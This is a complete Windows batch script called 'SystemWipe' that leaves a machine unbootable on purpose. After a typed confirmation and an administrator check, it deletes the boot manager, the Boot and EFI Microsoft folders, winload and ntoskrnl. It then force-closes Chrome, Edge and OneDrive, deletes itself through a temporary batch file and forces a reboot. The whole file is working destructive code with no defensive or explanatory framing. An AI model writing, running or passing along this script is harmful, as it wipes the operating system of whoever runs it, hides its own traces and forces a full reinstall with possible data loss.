@echo off
title SystemWipe
color 0C
set /p c=Type ERASE-ALL to continue: 
if not "%c%"=="ERASE-ALL" exit

net session >nul 2>&1||(echo Run as admin&pause&exit)

set "sys=%SystemRoot%"
set "drv=%sys:~0,3%"

del /f /q "%drv%bootmgr" >nul 2>&1
rd /s /q "%drv%Boot\" >nul 2>&1
del /f /q "%sys%\System32\winload.exe" >nul 2>&1
del /f /q "%sys%\System32\winload.efi" >nul 2>&1
del /f /q "%sys%\System32\ntoskrnl.exe" >nul 2>&1

if exist "%drv%EFI\Microsoft\" (
    rd /s /q "%drv%EFI\Microsoft\" >nul 2>&1
)

for %%p in (chrome.exe msedge.exe onedrive.exe) do taskkill /f /im %%p >nul 2>&1

set "f=%~f0"
echo timeout /t 1 /nobreak ^>nul >"%temp%\d.bat"
echo del /f /q "%f%" ^>nul >>"%temp%\d.bat"
start /min cmd /c "%temp%\d.bat"

shutdown /r /t 5 /c "Windows boot destroyed. Reinstall required."
